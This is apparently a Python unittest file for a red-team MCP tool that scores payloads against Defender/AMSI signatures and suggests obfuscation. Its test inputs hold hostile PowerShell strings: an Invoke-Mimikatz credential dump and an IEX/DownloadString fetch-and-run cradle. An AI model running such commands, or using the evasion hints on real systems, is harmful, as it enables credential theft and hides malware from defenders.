"""Static Defender / AMSI signature-evasion profiler tests."""

import unittest

from praetor import server
from praetor.tools.redteam._av_profile import (
    recommend_obfuscation,
    score_payload_evasion,
)


def _tool(name):
    return server.mcp._tool_manager._tools[name].fn


class TestRegistration(unittest.TestCase):
    def test_tool_is_registered(self):
        self.assertIn("profile_av_evasion", server.mcp._tool_manager._tools)


class TestScore(unittest.TestCase):
    def test_signature_hit_raises_score(self):
        out = score_payload_evasion("Invoke-Mimikatz -DumpCreds")
        self.assertGreaterEqual(out["score"], 10)
        self.assertIn("Invoke-Mimikatz", out["signature_hits"])
        self.assertTrue(any("fragment" in r for r in out["recommendations"]))

    def test_clean_payload_scores_low(self):
        out = score_payload_evasion("Write-Host 'hello'")
        self.assertEqual(out["signature_hits"], [])
        self.assertLess(out["score"], 20)

    def test_high_entropy_flag(self):
        packed = bytes(range(256)) * 4
        out = score_payload_evasion(packed)
        self.assertGreaterEqual(out["entropy"], 7.0)
        self.assertIn("high_entropy_packed", out["flags"])

    def test_encoded_marker_detected(self):
        out = score_payload_evasion(
            "powershell -EncodedCommand ZQBjAGgAbw=="
        )
        self.assertIn("-EncodedCommand", out["encoded_markers"])

    def test_multiple_signatures_stack(self):
        text = "IEX (New-Object Net.WebClient).DownloadString('http://x'); VirtualAlloc"
        out = score_payload_evasion(text)
        self.assertGreaterEqual(len(out["signature_hits"]), 3)
        self.assertGreater(out["score"], 20)


class TestRecommend(unittest.TestCase):
    def test_powershell_hints(self):
        hints = recommend_obfuscation("powershell")
        self.assertTrue(any("T1059" in h for h in hints))

    def test_unknown_payload_type_falls_back(self):
        hints = recommend_obfuscation("rust-bin")
        self.assertTrue(hints)
        self.assertTrue(any("T1027" in h for h in hints))

    def test_alias_resolves(self):
        a = recommend_obfuscation("ps1")
        b = recommend_obfuscation("powershell")
        self.assertEqual(a, b)


class TestMcpTool(unittest.IsolatedAsyncioTestCase):
    async def test_tool_returns_profile(self):
        out = await _tool("profile_av_evasion")(
            payload="IEX (New-Object Net.WebClient).DownloadString('x')",
            payload_type="powershell",
        )
        self.assertIn("score", out)
        self.assertIn("techniques", out)
        self.assertEqual(out["payload_type"], "powershell")

    async def test_tool_rejects_empty(self):
        out = await _tool("profile_av_evasion")(payload="", payload_type="powershell")
        self.assertIn("error", out)


if __name__ == "__main__":
    unittest.main()
